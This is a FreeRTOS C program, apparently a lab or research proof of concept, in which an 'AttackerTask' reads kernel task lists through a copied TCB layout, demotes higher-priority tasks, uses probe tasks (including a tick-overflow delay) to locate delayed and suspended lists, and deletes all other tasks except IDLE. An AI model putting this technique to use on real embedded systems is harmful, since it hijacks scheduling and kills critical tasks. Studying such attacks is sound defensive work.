#include "FreeRTOS.h"
#include "task.h"
#include "list.h"
#include "uart.h"

#define MAX_RTOS_PRIORITY        ((UBaseType_t)(configMAX_PRIORITIES - 1U)) // will be eight
#define mainTASK_PRIORITY    2
#define attacker_priority ((UBaseType_t)(configMAX_PRIORITIES - 1U))
#define MAX_NUM_OF_TASKS 20

typedef struct AttackTCB
    {
        volatile StackType_t *pxTopOfStack;

        #if ( portUSING_MPU_WRAPPERS == 1 )
            xMPU_SETTINGS xMPUSettings;
        #endif

        #if ( configUSE_CORE_AFFINITY == 1 ) && ( configNUMBER_OF_CORES > 1 )
            UBaseType_t uxCoreAffinityMask;
        #endif

            ListItem_t xStateListItem;
            ListItem_t xEventListItem;
            UBaseType_t uxPriority;
            StackType_t *pxStack;

        #if ( configNUMBER_OF_CORES > 1 )
            volatile BaseType_t xTaskRunState;
            UBaseType_t uxTaskAttributes;
        #endif

            char pcTaskName[ configMAX_TASK_NAME_LEN ];
        } AttackTCB_t;

typedef struct
    {
        AttackTCB_t *pxTCB;
        const char *pcListName;
    } DiscoveredTask_t;

// Task functions 
void vTask_Impt_tsk_Imm(void *pvParameters);
void vTask_Impt_tsk_waiting(void *pvParameters);
void vTaskFunction(void *pvParameters);
void vTaskFunction_2(void *pvParameters);
void vTaskAttack(void *pvParameters);

// attack utilities 

static void delete_discovered_tasks(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter,  AttackTCB_t *attacker_tcb);
void fake_delay_task(void *pvParameters);
void fake_overflow_delay_task(void *pvParameters);
void fake_suspend_task(void *pvParameters);
static void add_discovered_task(DiscoveredTask_t * discovered_TCBs_array, UBaseType_t  *task_counter, AttackTCB_t * discovered_tcb, const char * list_name );
static void scan_list(List_t *list, DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, const char * list_name);
static void print_task_array(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter);
static void demote_high_priority_tasks( DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter, AttackTCB_t *attacker_tcb, UBaseType_t threshold_priority, UBaseType_t new_priority);

TaskHandle_t my_handler;

int main(int argc, char **argv){

	(void) argc;
	(void) argv;

    UART_init();

	xTaskCreate(
		vTaskFunction,
		"Task1",
		configMINIMAL_STACK_SIZE,
		NULL,
		mainTASK_PRIORITY, // normal priority 
		NULL
	);

	xTaskCreate(
		vTaskFunction_2,
		"Task2",
		configMINIMAL_STACK_SIZE,
		NULL,
		mainTASK_PRIORITY, // normal priority 
		NULL
	);

	xTaskCreate(
		vTask_Impt_tsk_Imm,
		"Impt_tsk_Imm",
		configMINIMAL_STACK_SIZE,
		NULL,
		MAX_RTOS_PRIORITY, // max priority 
		NULL
	);


	xTaskCreate(
		vTask_Impt_tsk_waiting,
		"Impt_tsk_waiting",
		configMINIMAL_STACK_SIZE,
		NULL,
		MAX_RTOS_PRIORITY, // max priority 
		NULL
	);

    xTaskCreate(
		vTaskAttack,
		"AttackerTask",
		1024,
		NULL,
		attacker_priority, // normal priority 
		&my_handler
	);

	vTaskStartScheduler();

    for( ; ; );
}

/* Task Functions */


void vTaskAttack(void *pvParameters) {

	(void) pvParameters;

    taskENTER_CRITICAL();  // so the other tasks with higher priority dont preempt

    // now we need to get rid of those ready tasks with higher priority, so lets find them first and then make their priority lower, then call the other made up tasks with one bigger priority, then we continue with the tcb gathering, and then we set everybody to zero

    AttackTCB_t *attacker_tcb = (AttackTCB_t *) my_handler;

    DiscoveredTask_t discovered_TCBs_array[MAX_NUM_OF_TASKS];

    UBaseType_t task_counter = 0;

    List_t *my_ready_list = attacker_tcb->xStateListItem.pxContainer;

	// here we find the base of the ready list 
	List_t *ready_base = my_ready_list - attacker_tcb->uxPriority;	

for (UBaseType_t p = 0; p < configMAX_PRIORITIES; p++)
    {
        scan_list(&ready_base[p],
                  discovered_TCBs_array,
                  &task_counter,
                  "READY");
    }

UART_printf("tasks with higher or equal priority in the ready list : \n");
    for(UBaseType_t i = 0; i < task_counter; i ++){
        if(discovered_TCBs_array[i].pxTCB->uxPriority >= attacker_priority ){
            	UART_printf(" task=%s priority=%u stack_top=%p from %s\n",
               discovered_TCBs_array[i].pxTCB->pcTaskName,
               (unsigned) discovered_TCBs_array[i].pxTCB->uxPriority,
               (void *) discovered_TCBs_array[i].pxTCB->pxTopOfStack, discovered_TCBs_array[i].pcListName); 
        }
    }



        /*
     * Lower all tasks with priority >= attacker priority,
     * except the attacker itself.
     *
     * This means when we exit critical, those max-priority tasks
     * cannot immediately steal the CPU.
     */
    UBaseType_t less_priority = 1;
    demote_high_priority_tasks(discovered_TCBs_array,
                               task_counter,
                               attacker_tcb,
                               attacker_priority,
                               less_priority);

    vTaskPrioritySet(my_handler, MAX_RTOS_PRIORITY);  // to be sure still have at least round robin turn, if there are delayed tasks that become ready in future with max priority

    taskEXIT_CRITICAL();
	
	TaskHandle_t hDelayProbe;
	TaskHandle_t hOverflowDelayProbe;
	TaskHandle_t hSuspendProbe;

    xTaskCreate(fake_overflow_delay_task,
                "OverflowProbe",
                configMINIMAL_STACK_SIZE,
                NULL,
                attacker_priority -1, // to be sure it immediately goes to the delay list, eventhough there might be other delayed tasks that are now ready and are in the ready list
                &hOverflowDelayProbe);

	
	xTaskCreate(fake_delay_task,
				"DelayProbe",
				configMINIMAL_STACK_SIZE,
				NULL,
				attacker_priority -1,
				&hDelayProbe);

    xTaskCreate(fake_suspend_task,
                "SuspendProbe",
                configMINIMAL_STACK_SIZE,
                NULL,
                attacker_priority -1,
                &hSuspendProbe);

    vTaskSuspend(hSuspendProbe); // its already in the suspend list

    /*
       Give the higher-priority delay probes a chance to run,
       call vTaskDelay(), and block themselves.
    */
    vTaskDelay(100); // enough time the overflow reaches the big delay.

    taskENTER_CRITICAL();

    // inspect the TCBs
    AttackTCB_t *delay_tcb    = (AttackTCB_t *) hDelayProbe;
    AttackTCB_t *overflow_tcb = (AttackTCB_t *) hOverflowDelayProbe;
    AttackTCB_t *suspend_tcb  = (AttackTCB_t *) hSuspendProbe;

    List_t *normal_delay_list = delay_tcb->xStateListItem.pxContainer;
    List_t *overflow_delay_list = overflow_tcb->xStateListItem.pxContainer;
    List_t *suspended_list = suspend_tcb->xStateListItem.pxContainer;




    // still need to check the ready list because some of the delayed one might now be in the ready list
DiscoveredTask_t after_array[MAX_NUM_OF_TASKS];
UBaseType_t after_count = 0;

scan_list(normal_delay_list, after_array, &after_count, "DELAYED");
scan_list(overflow_delay_list, after_array, &after_count, "OVERFLOW_DELAYED");
scan_list(suspended_list, after_array, &after_count, "SUSPENDED");

for (UBaseType_t p = 0; p < configMAX_PRIORITIES; p++)
{
    scan_list(&ready_base[p], after_array, &after_count, "READY_AFTER");
}

print_task_array(after_array, after_count);
    //prints the updated priorites.

    taskEXIT_CRITICAL();

/* Delete every discovered task except attacker and IDLE. */
delete_discovered_tasks(discovered_TCBs_array,
                        task_counter,
                        attacker_tcb);

UART_printf("All discovered victim/probe tasks deleted. Attacker continues.\n");

    for (;;) {
        
    UART_printf("attack is finished and everybody is deleted \n");
		vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

static void demote_high_priority_tasks( DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter, AttackTCB_t *attacker_tcb, UBaseType_t threshold_priority, UBaseType_t new_priority)
{
    for (UBaseType_t i = 0; i < task_counter; i++)
    {
        AttackTCB_t *tcb = discovered_TCBs_array[i].pxTCB;

        if (tcb == NULL)
        {
            continue;
        }

        /* Do not demote yourself, or you may lose CPU immediately. */
        if (tcb == attacker_tcb)
        {
            continue;
        }

        if (tcb->uxPriority >= threshold_priority)
        {
            vTaskPrioritySet((TaskHandle_t)tcb, new_priority);
        }
    }
}

static void delete_discovered_tasks(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter,  AttackTCB_t *attacker_tcb)
{
    for (UBaseType_t i = 0; i < task_counter; i++)
    {
        AttackTCB_t *tcb = discovered_TCBs_array[i].pxTCB;

        if (tcb == NULL)
        {
            continue;
        }

        // Do not delete attacker
        if (tcb == attacker_tcb)
        {
            continue;
        }

//  Do not delete the IDLE task.
   
        if (tcb->uxPriority == 0 &&
            tcb->pcTaskName[0] == 'I' &&
            tcb->pcTaskName[1] == 'D' &&
            tcb->pcTaskName[2] == 'L' &&
            tcb->pcTaskName[3] == 'E')
        {
            continue;
        }

        UART_printf("Deleting task=%s priority=%u\n",
                    tcb->pcTaskName,
                    (unsigned)tcb->uxPriority);

        vTaskDelete((TaskHandle_t)tcb);
    }
}

static void add_discovered_task(DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, AttackTCB_t * discovered_tcb, const char * list_name ){
    for(UBaseType_t i = 0; i < *task_counter; i++){
		if (discovered_TCBs_array[i].pxTCB == discovered_tcb){
			return;
		}
	}
    discovered_TCBs_array[*task_counter].pxTCB = discovered_tcb;
    discovered_TCBs_array[*task_counter].pcListName = list_name;
    (*task_counter)++;
}

static void scan_list(List_t *list, DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, const char * list_name)
{
    
    if ((list == NULL) || (list->uxNumberOfItems == 0) || (*task_counter == MAX_NUM_OF_TASKS))
    {
        return;
    }

    UBaseType_t i = 0;
    ListItem_t currentItem = *(list->xListEnd.pxNext);

    while((i < list->uxNumberOfItems) && (*task_counter < MAX_NUM_OF_TASKS)){
            add_discovered_task(discovered_TCBs_array, task_counter, currentItem.pvOwner, list_name);
		i++;
        currentItem = *(currentItem.pxNext);
    }
}

static void print_task_array(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter){
	
	for (UBaseType_t i = 0; i < task_counter; i++){
		UART_printf("task=%s priority=%u stack_top=%p from %s\n",
               discovered_TCBs_array[i].pxTCB->pcTaskName,
               (unsigned) discovered_TCBs_array[i].pxTCB->uxPriority,
               (void *) discovered_TCBs_array[i].pxTCB->pxTopOfStack, discovered_TCBs_array[i].pcListName);
	}
}

void fake_delay_task(void *pvParameters) {

	(void) pvParameters;

    UART_printf("fake_normal_delay \n");
	vTaskDelay(pdMS_TO_TICKS(5000));

    for (;;) {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void fake_overflow_delay_task(void *pvParameters)
{
    UART_printf("overflow_delay \n");
    TickType_t now;
    TickType_t maxTick;
    TickType_t overflowDelay;

    /*
     * Wait until now > 2 so the computed delay is not 0
     * and not exactly portMAX_DELAY.
     */
    do
    {
        now = xTaskGetTickCount();

        if (now <= 2)
        {
            vTaskDelay(1);
        }
    } while (now <= 2);

    /*
     * Maximum TickType_t value:
     * 16-bit ticks: 0xFFFF
     * 32-bit ticks: 0xFFFFFFFF
     */
    maxTick = (TickType_t) ~(TickType_t) 0;

    /*
     * Choose a delay that causes:
     * 
     *     now + overflowDelay
     *
     * to wrap around to 1.
     *
     * Example with 16-bit ticks:
     *     maxTick = 65535
     *     now = 100
     *     overflowDelay = 65535 - 100 + 2 = 65437
     *     wake tick = 100 + 65437 = 65537 -> wraps to 1
     *
     * Since 1 < now, FreeRTOS classifies it as an overflow delayed task.
     */
    overflowDelay = (TickType_t)(maxTick - now + 2U);
    
    vTaskDelay(overflowDelay);

    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}




void fake_suspend_task(void *arg)
{
    UART_printf("suspended\n");
    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}




void vTask_Impt_tsk_Imm(void *pvParameters) {

	(void) pvParameters;
    

    for (;;) {

        UART_printf("Immediate guy\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

// even tho its highest priority, it is a delay type task 
void vTask_Impt_tsk_waiting(void *pvParameters) {

	(void) pvParameters;
     UART_printf("Impt_tsk_waiting started, now delaying\n");
    vTaskDelay(pdMS_TO_TICKS(1000));

    for (;;) {

        UART_printf("Imediate guy on the delay list but with highest priority\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}


void vTaskFunction(void *pvParameters) {

	(void) pvParameters;

    for (;;) {

        UART_printf("first guy\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void vTaskFunction_2(void *pvParameters) {

	(void) pvParameters;

    for (;;) {

        UART_printf("2nd guy\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}